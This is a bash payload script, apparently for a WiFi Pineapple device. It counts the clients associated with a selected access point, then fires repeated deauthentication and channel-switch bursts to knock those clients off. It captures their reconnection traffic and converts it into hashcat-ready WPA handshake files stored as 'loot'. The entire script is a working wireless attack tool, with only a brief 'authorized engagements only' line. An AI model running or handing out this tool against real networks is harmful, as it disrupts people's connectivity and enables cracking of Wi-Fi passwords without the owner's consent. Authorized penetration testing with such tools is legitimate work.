#!/bin/bash
# Title: Device Finder / Deauther
# Author: DaGromflomite
# Description: For an access point selected in Recon: first SILENTLY read how many clients
#   are ASSOCIATED to it straight from the AP's own beacon (BSS Load / station count) - this
#   reveals sleeping/idle clients that Recon never sees transmit. It tells you the count
#   (or "unavailable" / "0"), then - only on your choice - deauths (or CSA, or both) to wake
#   and surface those clients and capture handshakes. It never blind-sprays: if the count is
#   0 or the AP doesn't advertise one, it asks "deauth anyway?" and leaves the call to you.
# Version: 1.0
#
# Modeled on DaGromflomite/hidden_network_reauth (same recon/access_point context):
#  - target from _RECON_SELECTED_AP_* ; channel locked with PINEAPPLE_EXAMINE_BSSID
#  - deauth via PINEAPPLE_DEAUTH_CLIENT_ALL / _CSA ; full capture via tcpdump on wlan1mon
#  - convert with hcxpcapngtool --all ; report clients surfaced + handshake crackable/none
# Authorized engagements only.

export PATH="/usr/sbin:/usr/bin:/sbin:/bin:/mmc/usr/sbin:/mmc/usr/bin:$PATH"

# ---- target from the Recon selection ----
bssid="${_RECON_SELECTED_AP_BSSID:-${_RECON_SELECTED_AP_MAC_ADDRESS:-}}"
channel="${_RECON_SELECTED_AP_CHANNEL:-}"
ssid="${_RECON_SELECTED_AP_SSID:-${_RECON_SELECTED_AP_BEACONED_SSID:-AP}}"
enc="${_RECON_SELECTED_AP_ENCRYPTION_TYPE:-unknown}"
seen_clients="${_RECON_SELECTED_AP_CLIENT_COUNT:-0}"
ssid="${ssid//$'\n'/ }"; ssid="${ssid//$'\r'/ }"; ssid="${ssid//$'\t'/ }"

YES="${DUCKYSCRIPT_USER_CONFIRMED:-1}"
capture_active=0; channel_locked=0; tcpdump_pid=""; pcap_file=""
BPY=/tmp/devfinder_bssload.py

fail(){ LOG "$1"; ERROR_DIALOG "$1"; exit 1; }
cleanup(){
    if (( capture_active )); then
        if [[ -n "$tcpdump_pid" ]] && kill -0 "$tcpdump_pid" 2>/dev/null; then
            kill -INT "$tcpdump_pid" 2>/dev/null; wait "$tcpdump_pid" 2>/dev/null
        fi
        capture_active=0
    fi
    if (( channel_locked )); then
        PINEAPPLE_EXAMINE_RESET && channel_locked=0 || LOG "Failed to resume channel hopping"
    fi
    rm -f "$BPY" 2>/dev/null
}
trap cleanup EXIT
trap 'exit 130' INT
trap 'exit 143' TERM

# ---- must be launched on an AP from Recon ----
if [[ ! "$bssid" =~ ^([[:xdigit:]]{2}:){5}[[:xdigit:]]{2}$ ]] || [[ ! "$channel" =~ ^[0-9]+$ ]]; then
    fail "Select an access point in Recon first (BSSID and channel required)."
fi
[[ -d /sys/class/net/wlan1mon ]] || fail "wlan1mon unavailable. Start Wi-Fi Recon first."
command -v tcpdump >/dev/null 2>&1 || fail "tcpdump is required."

# ---- embedded BSS Load parser: pull Station Count (tag 11) from the target's beacon ----
cat > "$BPY" <<'PY'
import sys, struct
want = sys.argv[2].lower() if len(sys.argv) > 2 else None
def run(path):
    try: f = open(path, 'rb')
    except: return None
    gh = f.read(24)
    if len(gh) < 24: return None
    m = gh[:4]
    en = '<' if m == b'\xd4\xc3\xb2\xa1' else ('>' if m == b'\xa1\xb2\xc3\xd4' else None)
    if en is None: return None
    sta = None
    while True:
        rh = f.read(16)
        if len(rh) < 16: break
        _, _, incl, _ = struct.unpack(en + 'IIII', rh)
        d = f.read(incl)
        if len(d) < incl: break
        if len(d) < 4: continue
        rl = struct.unpack('<H', d[2:4])[0]
        if len(d) < rl + 36 or d[rl] != 0x80: continue
        b = ':'.join('%02x' % x for x in d[rl + 16:rl + 22])
        if want and b != want: continue
        i = rl + 36
        while i + 2 <= len(d):
            t = d[i]; l = d[i + 1]
            if i + 2 + l > len(d): break
            if t == 11 and l >= 2: sta = d[i + 2] | (d[i + 3] << 8)
            i += 2 + l
    return sta
s = run(sys.argv[1])
print('' if s is None else s)
PY

LOG ""
LOG "== Device Finder / Deauther =="
LOG "Target: $ssid"
LOG "BSSID:  $bssid  ch $channel"
LED MAGENTA 2>/dev/null

# ---- lock the AP channel and sample its beacon for the associated-client count ----
channel_locked=1
PINEAPPLE_EXAMINE_BSSID "$bssid" 20 || fail "Could not lock the AP channel."
beac="/tmp/devfinder_beac-$$.pcap"
timeout 6 tcpdump -i wlan1mon -s 256 -U -w "$beac" "type mgt subtype beacon and wlan host $bssid" >/dev/null 2>&1
stacount=$(python3 "$BPY" "$beac" "$bssid" 2>/dev/null | head -1)
rm -f "$beac" 2>/dev/null

# ---- report the count (the silent "is anyone home?" answer) ----
if [[ "$stacount" =~ ^[0-9]+$ ]]; then
    LOG "AP reports $stacount associated client(s) (from BSS Load)"
    countmsg="$ssid reports $stacount associated client(s)."
    known=1; n=$stacount
else
    LOG "AP does not advertise a client count (no BSS Load element)"
    countmsg="$ssid does not advertise a client count. (Recon has observed $seen_clients.)"
    known=0; n=-1
fi

# ---- PMF/WPA3 note: plain deauth is ignored, steer to CSA ----
pmf_note=""
printf '%s' "$enc" | grep -qi "wpa3\|sae" && pmf_note="
NOTE: looks like WPA3/PMF - plain deauth is usually ignored; use CSA."

# ---- decide whether to proceed (never blind: inform, then ask) ----
proceed=0
if (( known )) && (( n > 0 )); then
    proceed=1
elif (( known )) && (( n == 0 )); then
    conf=$(CONFIRMATION_DIALOG "$countmsg
Deauth anyway? (rarely worth it at 0 clients)$pmf_note") || exit 0
    [[ "$conf" == "$YES" ]] && proceed=1 || { PROMPT "No clients reported - nothing to do."; exit 0; }
else
    conf=$(CONFIRMATION_DIALOG "$countmsg
Deauth-probe anyway to surface any clients?$pmf_note") || exit 0
    [[ "$conf" == "$YES" ]] && proceed=1 || exit 0
fi
(( proceed )) || exit 0

# ---- choose the action ----
csa="Channel-Switch (CSA)"; all="Deauth all clients"; both="Combined (deauth + CSA)"
mode=$(LIST_PICKER "Action for $ssid:" "$both" "$all" "$csa" "$both") || exit 0
conf=$(CONFIRMATION_DIALOG "$mode on
$ssid ($bssid) ch $channel ?$pmf_note") || exit 0
[[ "$conf" == "$YES" ]] || exit 0

# ---- full-frame capture during the burst (re-lock the channel over the window) ----
mkdir -p /root/loot/pcap || fail "Cannot create pcap loot directory."
pcap_file="/root/loot/pcap/devfinder-$(date +%Y%m%d-%H%M%S)-$$.pcap"
( set -o noclobber; : > "$pcap_file" ) || fail "Cannot reserve pcap file."
channel_locked=1
PINEAPPLE_EXAMINE_BSSID "$bssid" 45 || fail "Could not lock the AP channel."
LED AMBER 2>/dev/null
tcpdump -i wlan1mon -s 0 -U -w "$pcap_file" >/dev/null 2>&1 &
tcpdump_pid=$!; capture_active=1; sleep 1
kill -0 "$tcpdump_pid" 2>/dev/null || fail "Capture failed to start (tcpdump)."
LOG "Capturing on ch $channel - firing $mode"

send_reauth(){
    case "$mode" in
        "$csa")  PINEAPPLE_DEAUTH_CLIENT_CSA "$bssid" "$channel" ;;
        "$all")  PINEAPPLE_DEAUTH_CLIENT_ALL "$bssid" "FF:FF:FF:FF:FF:FF" "$channel" ;;
        "$both") PINEAPPLE_DEAUTH_CLIENT_ALL "$bssid" "FF:FF:FF:FF:FF:FF" "$channel"
                 PINEAPPLE_DEAUTH_CLIENT_CSA "$bssid" "$channel" ;;
    esac
}
for b in 1 2 3; do send_reauth; LOG "burst $b/3"; sleep 10; done
sleep 4
cleanup   # stop capture + release the channel

# ---- who surfaced? unique client MACs tied to the target (minus AP + broadcast) ----
lb=$(printf '%s' "$bssid" | tr 'A-Z' 'a-z')
clients_seen=$(tcpdump -nn -e -r "$pcap_file" \
    "wlan host $bssid and (wlan type data or wlan subtype assoc-req or wlan subtype reassoc-req)" 2>/dev/null \
    | grep -oiE "([0-9a-f]{2}:){5}[0-9a-f]{2}" | tr 'A-Z' 'a-z' \
    | grep -vx "$lb" | grep -vx "ff:ff:ff:ff:ff:ff" | sort -u | sed '/^$/d')
nseen=$(printf '%s\n' "$clients_seen" | sed '/^$/d' | grep -c .)

# ---- handshakes (hashcat 22000, --all so late-M2 pairs aren't dropped) ----
out=""; tgt=0
if command -v hcxpcapngtool >/dev/null 2>&1; then
    mkdir -p /root/loot/handshakes
    out="/root/loot/handshakes/devfinder-$(date +%Y%m%d-%H%M%S).hc22000"
    hcxpcapngtool --all -o "$out" "$pcap_file" >/dev/null 2>&1
    tb=$(printf '%s' "$lb" | tr -d ':')
    tgt=$(grep -a '^WPA' "$out" 2>/dev/null | awk -F'*' -v b="$tb" 'tolower($4)==b{c++} END{print c+0}')
    [ "${tgt:-0}" -gt 0 ] || { rm -f "$out" 2>/dev/null; out=""; }
fi
tgt=${tgt:-0}

# ---- report ----
if (( nseen > 0 )); then LED GREEN 2>/dev/null; else LED RED 2>/dev/null; fi
msg="Device Finder - $ssid
BSS Load count: ${stacount:-n/a}
Clients surfaced: $nseen"
[ "$nseen" -gt 0 ] && msg="$msg
$(printf '%s\n' "$clients_seen" | head -8)"
if [ "$tgt" -gt 0 ]; then
    msg="$msg
Handshake: CRACKABLE ($tgt) -> $out"
else
    msg="$msg
Handshake: none crackable yet"
    [ -s "$pcap_file" ] || { rm -f "$pcap_file" 2>/dev/null; pcap_file="(empty - discarded)"; }
fi
msg="$msg
pcap: $pcap_file"
LOG "$msg"
ALERT "$msg"
exit 0
